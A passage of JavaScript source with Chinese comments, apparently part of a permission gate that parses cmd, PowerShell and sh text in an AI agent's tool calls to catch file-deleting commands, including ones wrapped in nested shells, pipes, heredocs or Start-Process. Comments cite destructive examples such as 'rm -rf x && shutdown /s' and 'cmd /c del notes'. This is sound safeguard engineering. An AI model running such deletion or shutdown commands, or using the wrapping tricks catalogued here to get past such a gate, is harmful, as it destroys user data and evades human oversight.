      let close = -1;
      if (!exact) close = stewardShellLineQuoteEnd(src, i, end);
      else if (c === "'") close = stewardShellSingleEnd(src, i, end, dialect);
      else { const dq = stewardShellDoubleEnd(src, i, end, dialect, nest); close = dq ? dq.close : -1; }
      if (close > i) { i = close + 1; continue; }
      if (exact) return i;   // 判不准的引号交回主循环(它会退回逐行规则)
    }
    i++;
  }
  return i;
}
// 词法主体:把 [from, end) 切成简单命令(段)。段 = { start, end, piped, exact, toks, bodies, code }:
//   toks   —— 段里的词 [{value, quoted, start, end, hereString?}](引号去掉、内容原样;转义字符原样保留;重定向与它的目标不算词;
//             here-string 是一个带引号的词,值是正文);
//   bodies —— 这一段的 heredoc 正文的原文区间(不在任何段的区间里);
//   code   —— 引号 / here-string / heredoc 里会执行的命令替换的原文区间;
//   exact  —— 这一段全程按精确规则切的(中途退回逐行规则的为 false)。
// 另返回 comments:按精确规则认出的注释的原文区间(只给正则扫描抹掉用 —— 注释里的「rm 旧文件」不是命令)。
// 切分点:换行、; & && | || { } )、命令头位置的 ( 与 $( @( 的开头;piped = 这一段在 | 后面。
// untilParen:扫到配对的 ) 为止(给双引号里的 $( 找收尾),返回 { segs, stop: ) 的下标};判不准返回 null。顶层判不准时退回逐行规则,总有结果。
function stewardShellLex(src, dialect, from = 0, end = src.length, nest = 0, untilParen = false) {
  const segs = [];
  let exact = dialect !== 'cmd';
  let seg = stewardShellNewSeg(from, false, exact);
  let tok = null;
  let atHead = true;
  let depth = 0;
  const pending = [];   // 这一行上开了头、正文还没读的 heredoc
  const comments = [];
  const endTok = at => { if (tok) { tok.end = at; seg.toks.push(tok); tok = null; } };
  const word = at => { if (!tok) tok = { value: '', quoted: false, start: at, end: at }; return tok; };
  const cut = (at, next, nextPiped) => { endTok(at); seg.end = at; segs.push(seg); seg = stewardShellNewSeg(next, nextPiped, exact); atHead = true; };
  // 精确规则判不准:顶层从这个字符起退回逐行规则(同一个字符重新处理);找 $( 配对的嵌套扫描直接报判不准。
  const giveUp = () => { if (untilParen) return false; exact = false; seg.exact = false; pending.length = 0; return true; };
  let i = from;
  while (i < end) {
    const ch = src[i];
    const next = src[i + 1];
    // 续行:ps 是反引号、sh 是反斜杠(cmd 的 ^ 不认 —— 多切一段只会多问)。
    if (((dialect === 'ps' && ch === '`') || (dialect === 'sh' && ch === '\\')) && (next === '\n' || (next === '\r' && src[i + 2] === '\n'))) {
      endTok(i);
      i += next === '\r' ? 3 : 2;
      continue;
    }
    if (exact) {
      if ((dialect === 'ps' && ch === '`') || (dialect === 'sh' && ch === '\\')) {   // 转义:下一个字符原样进词,不当引号 / 分隔符
        word(i).value += src.slice(i, Math.min(i + 2, end));
        atHead = false;
        i += 2;
        continue;
      }
      if (!tok && ch === '#' && stewardShellCommentAt(src, i, from, dialect)) {
        const start = i;
        while (i < end && src[i] !== '\n' && src[i] !== '\r') i++;
        comments.push([start, i]);
        continue;
      }
      if (!tok && dialect === 'ps' && ch === '<' && next === '#') {
        const close = src.indexOf('#>', i + 2);
        if (close >= 0 && close + 2 <= end) { comments.push([i, close + 2]); i = close + 2; continue; }
        if (!giveUp()) return null;
        continue;
      }
      if (!tok && dialect === 'ps' && ch === '@' && (next === "'" || next === '"')) {
        const here = stewardShellHereString(src, i, end);
        if (here === null) { if (!giveUp()) return null; continue; }
        if (here) {
          const code = [];
          if (next === '"' && !stewardShellExpandCode(src, here.bodyStart, here.bodyEnd, dialect, nest, code)) { if (!giveUp()) return null; continue; }
          const t = word(i);
          t.quoted = true;
          t.hereString = true;
          t.value += src.slice(here.bodyStart, here.bodyEnd);
          seg.code.push(...code);
          atHead = false;
          i = here.next;
          continue;
        }
      }
      if (dialect === 'sh' && ch === '<' && next === '<' && src[i + 2] !== '<') {
        const doc = stewardShellHeredocOpen(src, i, end);
        if (!doc) { if (!giveUp()) return null; continue; }
        if (tok && !tok.quoted && /^\d*$/.test(tok.value)) tok = null;
        else endTok(i);
        pending.push({ delim: doc.delim, strip: doc.strip, expand: doc.expand, seg });
        i = doc.next;
        continue;
      }
      if (ch === '"' || ch === "'") {
        if (ch === '"') {
          const dq = stewardShellDoubleEnd(src, i, end, dialect, nest);
          if (dq) {
            const t = word(i);
            t.quoted = true;
            t.value += src.slice(i + 1, dq.close);
            seg.code.push(...dq.code);
            atHead = false;
            i = dq.close + 1;
            continue;
          }
        } else {
          const close = stewardShellSingleEnd(src, i, end, dialect);
          if (close > i) {
            const t = word(i);
            t.quoted = true;
            t.value += src.slice(i + 1, close);
            atHead = false;
            i = close + 1;
            continue;
          }
        }
        if (!giveUp()) return null;
        continue;
      }
      if (dialect === 'ps' && STEWARD_SHELL_PS_SMART_QUOTE.test(ch)) { if (!giveUp()) return null; continue; }
      if (dialect === 'sh' && ch === '`') {
        const code = [];
        const after = stewardShellSubstitution(src, i, end, dialect, nest, code);
        if (after < 0) { if (!giveUp()) return null; continue; }
        seg.code.push(...code);
        word(i).value += src.slice(i, after);
        atHead = false;
        i = after;
        continue;
      }
    } else if (ch === '"' || (ch === "'" && dialect !== 'cmd')) {
      // 逐行规则:引号不跨行,没配对的引号当普通字符;双引号里的 $( 之后到串尾当命令再判一遍(cmd 没有 $( 这回事)。
      const close = stewardShellLineQuoteEnd(src, i, end);
      if (close > i) {
        const t = word(i);
        t.quoted = true;
        const part = src.slice(i + 1, close);
        t.value += part;
        const sub = ch === '"' && dialect !== 'cmd' ? part.indexOf('$(') : -1;
        if (sub >= 0) seg.code.push([i + 1 + sub + 2, close]);
        atHead = false;
        i = close + 1;
        continue;
      }
    }
    if (ch === '\n' || ch === '\r') {
      cut(i, i + 1, false);
      if (pending.length && !(ch === '\r' && next === '\n')) {
        // 这一行读完了:依次读掉各个 heredoc 的正文(正文不进任何段,挂在开头那一段的 bodies 上)。
        let at = i + 1;
        let ok = true;
        for (const doc of pending) {
          const body = stewardShellHeredocBody(src, at, end, doc);
          const code = [];
          if (!body || (doc.expand && !stewardShellExpandCode(src, at, body.bodyEnd, dialect, nest, code))) { ok = false; break; }
          doc.seg.bodies.push({ start: at, end: body.bodyEnd });
          doc.seg.code.push(...code);
          at = body.next;
        }
        pending.length = 0;
        if (!ok) {   // 没收尾:正文逐行当命令判
          if (!giveUp()) return null;
          i++;
          continue;
        }
        seg.start = at;
        i = at;
        continue;
      }
      i++;
      continue;
    }
    if (ch === ';' || ch === '{' || ch === '}') { cut(i, i + 1, false); i++; continue; }
    if (ch === ')') {
      if (untilParen && depth === 0) {
        if (pending.length) return null;
        cut(i, i, false);
        return { segs, stop: i };
      }
      if (depth > 0) depth--;
      cut(i, i + 1, false);
      i++;
      continue;
    }
    if (ch === '&') {
      const pair = next === '&';
      cut(i, i + (pair ? 2 : 1), false);
      i += pair ? 2 : 1;
      continue;
    }
    if (ch === '|') {
      const pair = next === '|';
      cut(i, i + (pair ? 2 : 1), !pair);
      i += pair ? 2 : 1;
      continue;
    }
    if (ch === '(') {
      depth++;
      if (atHead || src[i - 1] === '$' || src[i - 1] === '@') { cut(i, i + 1, false); i++; continue; }
    }
    if (ch === '>' || ch === '<') {
      if (tok && !tok.quoted && /^\d*$/.test(tok.value)) tok = null;   // 2>nul 的 2 是重定向的一部分
      else endTok(i);
      i = stewardShellSkipRedirect(src, i, end, dialect, exact, nest);
      continue;
    }
    if (/\s/.test(ch)) { endTok(i); i++; continue; }
    word(i).value += ch;
    if (ch !== '$' && ch !== '@') atHead = false;
    i++;
  }
  if (untilParen) return null;
  endTok(end);
  seg.end = end;
  segs.push(seg);
  return { segs, stop: end, comments };
}
// 命令名:去掉 cmd 的 @ 前缀、路径(C:\Windows\System32\cmd.exe、/usr/bin/rm、Microsoft.PowerShell.Management\Remove-Item)与 .exe,小写。
function stewardShellHead(tok) {
  if (!tok) return '';
  const word = tok.quoted ? tok.value : tok.value.replace(/^@+/, '');
  return word.slice(Math.max(word.lastIndexOf('\\'), word.lastIndexOf('/')) + 1).replace(/\.(?:exe|com)$/i, '').toLowerCase();
}
// cmd 的 `if [/i] [not] exist x <命令>` / `if a==b <命令>` / `if errorlevel 1 <命令>`:返回条件之后那个词的下标;认不出就原样返回 i。
function stewardShellCmdIfEnd(toks, i) {
  const word = n => (toks[n] && !toks[n].quoted ? toks[n].value.toLowerCase() : '');
  let k = i + 1;
  if (word(k) === '/i') k++;
  if (word(k) === 'not') k++;
  const w = word(k);
  if (w === 'exist' || w === 'defined' || w === 'errorlevel' || w === 'cmdextversion') return k + 2;
  if (!toks[k]) return i;
  if (toks[k].value.includes('==')) return toks[k].value.endsWith('==') ? k + 2 : k + 1;
  if (toks[k + 1] && /^(?:==|equ|neq|lss|leq|gtr|geq)$/i.test(toks[k + 1].value)) return k + 3;
  return i;
}
// 跳过命令头前面垫的东西,返回命令名所在的下标。
function stewardShellCommandStart(toks) {
  let i = 0;
  for (let guard = 0; guard < 16 && i < toks.length; guard++) {
    const tok = toks[i];
    const head = stewardShellHead(tok);
    if (tok.value === '') { i++; continue; }
    if (!tok.quoted && STEWARD_SHELL_PREFIX_WORDS.includes(head)) {
      i++;
      while (i < toks.length && !toks[i].quoted && /^-./.test(toks[i].value)) i++;
      continue;
    }
    if (!tok.quoted && head === 'env') {
      i++;
      while (i < toks.length && !toks[i].quoted && /^(?:-.|[A-Za-z_]\w*=)/.test(toks[i].value)) i++;
      continue;
    }
    if (!tok.quoted && /^[A-Za-z_]\w*=/.test(tok.value)) { i++; continue; }                     // FOO=1 rm x
    if (!tok.quoted && /^\$[\w:]+$/.test(tok.value) && toks[i + 1] && !toks[i + 1].quoted && /^[+*/-]?=$/.test(toks[i + 1].value)) { i += 2; continue; }   // $r = del x
    if (!tok.quoted && head === 'if') { const k = stewardShellCmdIfEnd(toks, i); if (k > i) { i = k; continue; } }
    break;
  }
  return i;
}
// powershell / pwsh 后面哪个词开始是要跑的命令:-Command(及其前缀缩写)之后;没写 -Command 就是第一个不是开关的词
// (跳过带取值的开关);-File 跑的是脚本文件、-EncodedCommand 归间接构造那张表 —— 两者都不在这里判。
// 3.1 复核第三轮:开关也可以用 / 起头(`powershell /c "del x"`、`/Command` —— 两种 PowerShell 都认)。
function stewardShellPwshCommandAt(rest) {
  const k = rest.findIndex(tok => !tok.quoted && /^[-/](?:c|co|com|comm|comma|comman|command)$/i.test(tok.value));
  if (k >= 0) return k + 1;
  let j = 0;
  while (j < rest.length && !rest[j].quoted && /^[-/]/.test(rest[j].value)) {
    if (/^[-/](?:f|fi|fil|file|e|ec|en|enc|encodedcommand)$/i.test(rest[j].value)) return rest.length;
    j += /^[-/](?:executionpolicy|ep|ex|windowstyle|w|version|v|outputformat|of|o|inputformat|if|i|workingdirectory|wd|configurationname|psconsolefile|settingsfile)$/i.test(rest[j].value) ? 2 : 1;
  }
  return j;
}
// 3.1 复核第三轮:cmd 的 /c、/k 可以与命令粘在一起(`cmd /c"del x"`、`cmd /cdel x`),前面也可以先粘别的开关(`/q/c`)。
// 每段 `/X[:值]` 都以 / 起头、取值里没有 /,切法唯一。
const STEWARD_SHELL_CMD_SWITCH = /^(?:\/(?![ck])[a-z?](?::[a-z0-9]*)?)*\/[ck]/i;
// cmd /c 之后要跑的那段:开关之后的原文;cmd 还会去掉首尾各一个引号再跑(`/c "del "a b.txt""`),两种读法都判。
function stewardShellCmdNested(src, tok, end, depth) {
  const sw = STEWARD_SHELL_CMD_SWITCH.exec(tok.value)[0];
  const raw = src.slice(tok.start, tok.end);
  const rest = (raw.slice(0, sw.length).toLowerCase() === sw.toLowerCase()
    ? src.slice(tok.start + sw.length, end) : tok.value.slice(sw.length) + ' ' + src.slice(tok.end, end)).trim();
  const readings = [rest];
  const last = rest.lastIndexOf('"');
  if (rest[0] === '"' && last > 0) readings.push(rest.slice(1, last) + rest.slice(last + 1));
  return readings.some(text => text !== '' && stewardShellDeleteAt(text, depth + 1, 'cmd') >= 0);
}
// 3.1 复核第三轮:Start-Process / saps / start 要起的程序 + 它的参数拼成一条命令(-ArgumentList 是数组时 Start-Process 用空格接起来,
// 逗号当空格;`Start-Process powershell -ArgumentList "-c del notes"`、`saps pwsh '-NoProfile','-Command','del notes'`)。
const STEWARD_SHELL_SAPS_VALUED = Object.freeze(['credential', 'runas', 'workingdirectory', 'redirectstandarderror', 'redirectstandardinput',
  'redirectstandardoutput', 'rse', 'rsi', 'rso', 'windowstyle', 'verb', 'environment']);
function stewardShellStartProcessLine(rest) {
  let file = '';
  const args = [];
  for (let k = 0; k < rest.length; k++) {
    const tok = rest[k];
    const param = !tok.quoted && /^-[a-z]/i.test(tok.value) ? tok.value.slice(1).replace(/:.*$/, '').toLowerCase() : '';
    if (param) {
      if ('filepath'.startsWith(param) || param === 'pspath' || param === 'path') {
        if (k + 1 < rest.length) { file = rest[k + 1].value; k++; }
        continue;
      }
      if (!('argumentlist'.startsWith(param) || param === 'args') && STEWARD_SHELL_SAPS_VALUED.some(name => name.startsWith(param))) k++;
      continue;   // -ArgumentList 的取值当普通参数收;其余是开关(-Wait / -NoNewWindow / -PassThru …)
    }
    if (!file) file = tok.value;
    else args.push(tok.value);
  }
  return file ? [file, ...args].join(' ').replace(/,/g, ' ') : '';
}
// 删除动词后面有没有操作数(见那组头注:-x / --x 是开关,del 家族另把 /x 与单独的 / 当开关;`--` 之后、引号串都算;
// PowerShell 的 `-Path:notes.md` 冒号写法里冒号后面的是操作数,`-Recurse:$true` 不是)。
function stewardShellHasOperand(verb, rest) {
  const slashSwitches = STEWARD_SHELL_SLASH_SWITCH_VERBS.includes(verb);
  for (let k = 0; k < rest.length; k++) {
    const tok = rest[k];
    if (tok.quoted) { if (tok.value !== '') return true; continue; }
    const word = tok.value;
    if (word === '--') return k + 1 < rest.length;
    if (word.length > 1 && word[0] === '-') {
      const glued = /^--?[\w-]+:(.+)$/.exec(word);
      if (glued && !/^\$?(?:true|false)$/i.test(glued[1])) return true;
      continue;
    }
    if (slashSwitches && /^\/(?:[a-z?]+(?::\S*)?)?$/i.test(word)) continue;
    return true;
  }
  return false;
}
const STEWARD_SHELL_LAUNCHERS = Object.freeze(['cmd', 'powershell', 'pwsh', 'bash', 'sh', 'zsh', 'dash', 'ksh']);
function stewardShellTokensDelete(src, toks, piped, end, depth, dialect) {
  // 外壳叠得比上限还深:判不完就按「是删除」算(只在真的出现删除动词时;正常命令叠不到这么深)。
  if (depth > STEWARD_SHELL_MAX_DEPTH) return STEWARD_SHELL_DEEP_DELETE.test(src.slice(toks.length ? toks[0].start : end, end));
  const i = stewardShellCommandStart(toks);
  const verb = i < toks.length ? stewardShellHead(toks[i]) : '';
  const rest = toks.slice(i + 1);
  const argAfter = pattern => { const k = rest.findIndex(tok => !tok.quoted && pattern.test(tok.value)); return k >= 0 && k + 1 < rest.length ? k + 1 : -1; };
  if (STEWARD_SHELL_DELETE_VERBS.includes(verb)) {
    // `rd = 1`、`rm += 1`:是赋值(PowerShell 多行哈希表里的一行、脚本里的变量),不是命令。
    const assignment = rest.length && !rest[0].quoted && /^[+*/:-]?=/.test(rest[0].value);
    if (!assignment && (stewardShellHasOperand(verb, rest) || piped)) return true;
  }
  // 3.1 复核第三轮:ForEach-Object 按方法名调 Delete(`gci *.log | ForEach-Object Delete`、`% -MemberName Delete`)= 对每个文件调 FileInfo.Delete()。
  if (verb === 'foreach-object' || verb === '%' || verb === 'foreach') {
    for (let k = 0; k < rest.length; k++) {
      if (rest[k].value.toLowerCase() !== 'delete') continue;
      const prev = k > 0 && !rest[k - 1].quoted ? rest[k - 1].value.toLowerCase() : '';
      if (k === 0 || (prev.length >= 2 && '-membername'.startsWith(prev))) return true;
    }
  }
  if (verb === 'forfiles') { const k = argAfter(/^\/c$/i); if (k >= 0 && stewardShellDeleteAt(rest[k].value, depth + 1, 'cmd') >= 0) return true; }
  if (verb === 'xargs') {
    let k = 0;
    while (k < rest.length && !rest[k].quoted && rest[k].value.startsWith('-')) k += /^-[nILPdasE]$/.test(rest[k].value) ? 2 : 1;
    if (k < rest.length && stewardShellTokensDelete(src, rest.slice(k), true, end, depth + 1, dialect)) return true;
  }
  if (verb === 'find') { const k = argAfter(/^-(?:exec|execdir|ok|okdir)$/); if (k >= 0 && stewardShellTokensDelete(src, rest.slice(k), true, end, depth + 1, dialect)) return true; }
  if (verb === 'start-process' || verb === 'saps' || verb === 'start') {
    const line = stewardShellStartProcessLine(rest);
    if (line && stewardShellDeleteAt(line, depth + 1, dialect) >= 0) return true;
  }
  // 外壳把剩下的文字当命令跑 —— 不只在命令头:`start /b cmd /c del x`、`psexec \\h cmd /c del x`、`Start-Process powershell -c …` 里的外壳是参数;
  // 外壳名带引号也算(`"C:\Program Files\PowerShell\7\pwsh.exe" -c …`)。每种外壳只看这一段里【第一个】(cmd 的 /c 之后整行都是它的命令,
  // 后面再出现的 /c 是那条命令自己的事),递归一层、换成那个外壳的方言;全程线性。只剩一个引号串就判它的内容,否则判原文的剩余部分。
  const nested = (list, from, nestedDialect) => from < list.length && stewardShellDeleteAt(
    list.length - from === 1 && list[from].quoted ? list[from].value : src.slice(list[from].start, end), depth + 1, nestedDialect) >= 0;
  const launcherAt = names => toks.findIndex(tok => names.includes(stewardShellHead(tok)));
  const cmdAt = launcherAt(['cmd']);
  if (cmdAt >= 0) {
    const k = toks.findIndex((tok, at) => at > cmdAt && STEWARD_SHELL_CMD_SWITCH.test(tok.value));
    if (k >= 0 && stewardShellCmdNested(src, toks[k], end, depth)) return true;
  }
  const pwshAt = launcherAt(['powershell', 'pwsh']);
  if (pwshAt >= 0) {
    const after = toks.slice(pwshAt + 1);
    if (nested(after, stewardShellPwshCommandAt(after), 'ps')) return true;
  }
  const shAt = launcherAt(['bash', 'sh', 'zsh', 'dash', 'ksh']);
  if (shAt >= 0) {
    const k = toks.findIndex((tok, at) => at > shAt && !tok.quoted && /^-[a-z]*c[a-z]*$/i.test(tok.value));
    if (k >= 0 && k + 1 < toks.length && stewardShellDeleteAt(toks[k + 1].value, depth + 1, 'sh') >= 0) return true;
  }
  // 引号串里交给外壳跑的命令:以 `/c ` 开头(交给 cmd 的参数),或本身就以外壳开头
  // (runas /user:x "cmd /c del notes"、wmic process call create "cmd /c del notes")。
  for (const tok of toks) {
    if (!tok.quoted) continue;
    const slashC = /^\s*\/[ck]\s/i.test(tok.value);
    const quotedCmd = slashC ? tok.value.replace(/^\s*\/[ck]\s+/i, '')
      : (STEWARD_SHELL_LAUNCHERS.includes(stewardShellHead({ value: (tok.value.trim().split(/\s/)[0] || ''), quoted: false })) ? tok.value : '');
    if (quotedCmd && stewardShellDeleteAt(quotedCmd, depth + 1, slashC ? 'cmd' : dialect) >= 0) return true;
  }
  return false;
}
// 一段的全部判据:命令头与外壳(stewardShellTokensDelete)、引号 / 正文里的命令替换(code)、喂给外壳的正文与管道上游(feed)。
function stewardShellSegmentDelete(src, seg, depth, dialect, feed) {
  if (stewardShellTokensDelete(src, seg.toks, seg.piped, seg.end, depth, dialect)) return true;
  for (const [from, to] of seg.code) if (stewardShellDeleteAt(src.slice(from, to), depth + 1, dialect) >= 0) return true;
  const at = stewardShellCommandStart(seg.toks);
  const head = at < seg.toks.length ? stewardShellHead(seg.toks[at]) : '';
  if (!Object.prototype.hasOwnProperty.call(STEWARD_SHELL_STDIN_DIALECT, head)) return false;
  const fedDialect = STEWARD_SHELL_STDIN_DIALECT[head];
  const inputs = seg.bodies.map(body => src.slice(body.start, body.end));
  if (seg.piped) inputs.push(...feed.splice(0));   // 管道上游的东西只判一次
  return inputs.some(text => stewardShellDeleteAt(text, depth + 1, fedDialect) >= 0);
}
// 双引号里的命令替换只是 `cat` 一段 heredoc(CLI 写提交说明的惯用法 `git commit -m "$(cat <<'EOF' … EOF)"`):只产出文字,不跑别的。
function stewardShellHarmlessSub(text, dialect) {
  return stewardShellLex(text, dialect).segs.every(seg => seg.exact && !seg.code.length
    && (seg.toks.length ? seg.toks.length === 1 && !seg.toks[0].quoted && stewardShellHead(seg.toks[0]) === 'cat' : !seg.bodies.length));
}
// 只读的段(见那组头注):搜索 / 帮助命令、git grep|log|show|blame|commit;带命令替换或能跑外部命令的开关的不算。
// 按精确规则切的段看 code 区间(只是 cat 一段 heredoc 的不算);退回逐行规则的段照修前看 `$(` 与反引号。
function stewardShellInertSegment(src, seg, dialect) {
  if (seg.exact) {
    if (seg.code.some(([from, to]) => !stewardShellHarmlessSub(src.slice(from, to), dialect))) return false;
  } else {
    const piece = src.slice(seg.start, seg.end);
    if (piece.includes('$(') || piece.includes('`')) return false;
  }
  const toks = seg.toks;
  if (!toks.length) return false;
  const head = stewardShellHead(toks[0]);
  if (head === 'git') {
    let k = 1;
    while (k < toks.length && !toks[k].quoted && toks[k].value.startsWith('-')) {
      if (/^(?:-c$|--config-env\b|--exec-path\b)/.test(toks[k].value)) return false;
      k += toks[k].value === '-C' ? 2 : 1;
    }
    return k < toks.length && STEWARD_SHELL_INERT_GIT.includes(toks[k].value.toLowerCase());
  }
  if (!Object.prototype.hasOwnProperty.call(STEWARD_SHELL_INERT_HEADS, head)) return false;
  const risky = STEWARD_SHELL_INERT_HEADS[head];
  return !(risky && toks.some(tok => !tok.quoted && risky.test(tok.value)));
}
// 第一段「删东西」的命令的起点下标;没有返回 -1(只读的段跳过)。
function stewardShellDeleteAt(shellText, depth = 0, dialect = 'ps') {
  const src = String(shellText == null ? '' : shellText);
  // 外壳叠得比上限还深:判不完就按「是删除」算(只在真的出现删除动词时;正常命令叠不到这么深)。
  if (depth > STEWARD_SHELL_MAX_DEPTH) return STEWARD_SHELL_DEEP_DELETE.test(src) ? 0 : -1;
  let feed = [];   // 当前这条管道上游产出、可能被下游外壳当命令读的东西:引号串、heredoc 正文、命令名之后的原文
  for (const seg of stewardShellLex(src, dialect).segs) {
    if (!seg.piped) feed = [];
    if (seg.end > seg.start && !stewardShellInertSegment(src, seg, dialect) && stewardShellSegmentDelete(src, seg, depth, dialect, feed)) return seg.start;
    for (const tok of seg.toks) if (tok.quoted) feed.push(tok.value);
    for (const body of seg.bodies) feed.push(src.slice(body.start, body.end));
    const at = stewardShellCommandStart(seg.toks);
    if (at + 1 < seg.toks.length) feed.push(src.slice(seg.toks[at + 1].start, seg.end));
  }
  return -1;
}
// 写进文件的正文(与 ACC write_file 的 content、git_commit 的提交说明同一个口径:写脚本不等于跑脚本):
// sh 的 `cat <<'EOF' > f` / `tee f <<'EOF'`(后面不再接管道)的 heredoc 正文;ps 的 here-string 交给 Set-Content / Add-Content / Out-File
// (`@'…'@ | Set-Content f`、`Set-Content f -Value @'…'@`,后面不再接管道)。带命令替换的不算(替换照样会跑)。
const STEWARD_SHELL_PS_FILE_WRITERS = Object.freeze(['set-content', 'add-content', 'out-file', 'sc', 'ac']);
// 把只读的段、注释与写进文件的正文抹成空白(换行保留、下标不变),再交给那组正则 —— `grep "os.remove(" .` 里的 os.remove( 是要找的字,不是要跑的代码。
function stewardShellBlankInert(shellText, dialect = 'ps') {
  const src = String(shellText == null ? '' : shellText);
  let chars = null;
  const blank = (from, to) => {
    if (!chars) chars = src.split('');
    for (let i = from; i < to; i++) if (chars[i] !== '\n' && chars[i] !== '\r') chars[i] = ' ';
  };
  const lexed = stewardShellLex(src, dialect);
  const segs = lexed.segs;
  for (const [from, to] of lexed.comments) blank(from, to);
  const headOf = seg => { const at = seg ? stewardShellCommandStart(seg.toks) : 0; return seg && at < seg.toks.length ? stewardShellHead(seg.toks[at]) : ''; };
  const pipedOn = k => !!(segs[k] && segs[k].piped);
  for (let k = 0; k < segs.length; k++) {
    const seg = segs[k];
    if (seg.end <= seg.start) continue;
    if (stewardShellInertSegment(src, seg, dialect)) {
      blank(seg.start, seg.end);
      for (const body of seg.bodies) blank(body.start, body.end);
      continue;
    }
    if (!seg.exact || seg.code.length || pipedOn(k + 1)) continue;
    if (dialect === 'sh' && (headOf(seg) === 'cat' || headOf(seg) === 'tee')) for (const body of seg.bodies) blank(body.start, body.end);
    if (dialect === 'ps' && STEWARD_SHELL_PS_FILE_WRITERS.includes(headOf(seg))) for (const tok of seg.toks) if (tok.hereString) blank(tok.start, tok.end);
  }
  // `@'…'@ | Set-Content f`:here-string 自成一段,下一段是写文件的命令、且后面不再接管道。
  for (let k = 0; k + 1 < segs.length; k++) {
    const seg = segs[k];
    if (seg.exact && !seg.code.length && seg.toks.length === 1 && seg.toks[0].hereString && pipedOn(k + 1) && !pipedOn(k + 2)
      && dialect === 'ps' && STEWARD_SHELL_PS_FILE_WRITERS.includes(headOf(segs[k + 1]))) blank(seg.toks[0].start, seg.toks[0].end);
  }
  return chars ? chars.join('') : src;
}
// 单文件删除那组对一段文本的判定:只读的段抹掉之后扫正则;不是声明了非 shell 语言的脚本时,再按命令头判这段文本与各个叶子(headParts)。
// dialects:这次调用的外壳方言(stewardShellToolDialects),任一方言判出删除就算。
function stewardSingleDeleteTest(cmdText, patterns, nonShellCode, headParts, dialects = STEWARD_SHELL_ALL_DIALECTS) {
  const src = String(cmdText == null ? '' : cmdText).slice(0, STEWARD_EXEMPT_INPUT_CHARS);
  if (nonShellCode) return !!src && patterns.some(pattern => pattern.test(src));
  if (src) {
    for (const dialect of dialects) {
      const scan = stewardShellBlankInert(src, dialect);
      if (patterns.some(pattern => pattern.test(scan))) return true;
      if (stewardShellDeleteAt(src, 0, dialect) >= 0) return true;
    }
  }
  for (const part of (Array.isArray(headParts) ? headParts : [])) {
    if (typeof part !== 'string' || part === '' || part === src) continue;
    const text = part.slice(0, STEWARD_EXEMPT_INPUT_CHARS);
    if (dialects.some(dialect => stewardShellDeleteAt(text, 0, dialect) >= 0)) return true;
  }
  return false;
}
// 逐个叶子调用判(散文 / 载荷工具跳过;顶层说明字段不看;各按自己的语言)。
// 所有叶子【合起来】只看 STEWARD_EXEMPT_INPUT_CHARS 个字(与摊平窗口同一个量):批量派发 200 步、每步几千字的入参不该让判据线性放大;
// 超出窗口的那截没人看过 —— 智能自动因「没扫全」停下来问(stewardAutoAskScanIncomplete),管家因 scannedFully:false 不代批。
// commandOnly:摘掉顶层说明字段(判命中用);判「目标写在哪个叶子上」时传 false,说明字段也算(宁可多拦代批)。
function stewardSingleDeleteLeafTexts(leafCalls, visitLeaf, commandOnly = true) {
  let budget = STEWARD_EXEMPT_INPUT_CHARS;
  for (const call of (Array.isArray(leafCalls) ? leafCalls : [])) {
    if (budget <= 0) return false;
    const parts = [];
    const callInput = call && call.input;
    const cmdText = stewardExemptInputText(commandOnly ? stewardExemptCommandInput(callInput) : callInput, 0, null, parts).slice(0, budget);
    const leafParts = [];
    let left = budget;
    for (const part of parts) {
      if (left <= 0) break;
      leafParts.push(part.slice(0, left));
      left -= part.length + 1;
    }
    budget -= cmdText.length + 1;
    if (visitLeaf(call, cmdText, leafParts)) return true;
  }
  return false;
}
function stewardSingleDeleteHit(group, leafCalls) {
  return stewardSingleDeleteLeafTexts(leafCalls, (call, cmdText, leafParts) => stewardSingleDeleteApplies(call && call.name)
    && stewardSingleDeleteTest(cmdText, group.patterns, stewardExemptNonShellCode(call && call.input), leafParts, stewardShellToolDialects(call && call.name)));
}
// 摘录居中用:命中处的下标(正则与命令头取靠前的那个;摘录不知道是哪个工具,三种方言都看),没有返回 -1。
function stewardSingleDeleteLocate(cmdText, patterns) {
  const src = String(cmdText == null ? '' : cmdText);
  let center = -1;
  const take = at => { if (at >= 0 && (center < 0 || at < center)) center = at; };
  for (const dialect of STEWARD_SHELL_ALL_DIALECTS) {
    const scan = stewardShellBlankInert(src, dialect);
    for (const pattern of patterns) { const found = pattern.exec(scan); if (found) take(found.index); }
    take(stewardShellDeleteAt(src, 0, dialect));
  }
  return center;
}
// 127 波 2-bis ③:永久豁免的【唯一】判据。返回 null(不豁免)或 { by, category }:
//   by       —— 'tool_name'(名字就在清单里)/ 'structured_write'(结构化入参里的写型 HTTP 方法)/
//               'structured_delete'(3.1:桥接的删文件工具,见 stewardExemptStructuredDelete)/
//               'structured_close'(桥接的按名字关程序,见 stewardExemptStructuredClose)/
//               'structured_press'(在别的程序里按收不回的按钮,见 stewardExemptFinalPress)/
//               'command_text'(命令文本命中上面六组之一);三种名字判据对代叫目标与批量派发的每一步同样适用(stewardExemptCallTree)。
//   category —— STEWARD_EXEMPT_CATEGORY_LABELS 的键;工具名命中时为 null(名字本身就说明了是什么动作,
//               消息里直接点名工具)。结构化对外写归「对外发送」。
// stewardToolPermanentlyExempt 由它派生:07 nativeToolGate 只要布尔,13l steward_decide 还要说清原因 ——
// 布尔与原因各写一份判据必然漂移,所以布尔只是「原因非空」。
// 3.1 复核第二轮:它本身也只是 stewardExemptHits 的首条命中 —— 修前两边各写一份同序判据、靠单测逐样本对齐;
// 判据多了「展开代叫 / 派发」这一层之后再各写一份就是第三处漂移点。
function stewardExemptReason(toolName, input) {
  const first = stewardExemptHits(toolName, input).hits[0];
  return first ? { by: first.by, category: first.category } : null;
}
function stewardToolPermanentlyExempt(toolName, input) {
  return stewardExemptReason(toolName, input) !== null;
}
// 127 波 2-quater B1 ②(45 号文 §2-quater.1 取证 4/5):【全部】命中 + 底线标记 + 扫没扫全。
// stewardExemptReason 是首中即返 —— `rm -rf x && shutdown /s` 只报「删数据」,藏在后面的关机(底线项)看不见;
// 输入过 4000 字 / 嵌套过 4 层的部分又是静默不扫。代批(B2)要看的恰恰是这两样,所以另立一个【只读】的全量视图:
//   hits        —— [{by, category, floor}],顺序即判定顺序(工具名 → 结构化对外写 → 结构化删除(3.1)→ 五组按组序;
//                  前三种对展开后的每一个调用判,各报一条),stewardExemptReason 就是 hits[0];同一类别的
//                  底线 / 非底线子组合并成一条,floor 取「任一命中的子组是底线」;工具名命中恒为底线;
//                  删数据那一条再经 stewardExemptCatastrophicDelete 判一次,删的是整个盘 / 家目录就升成底线。
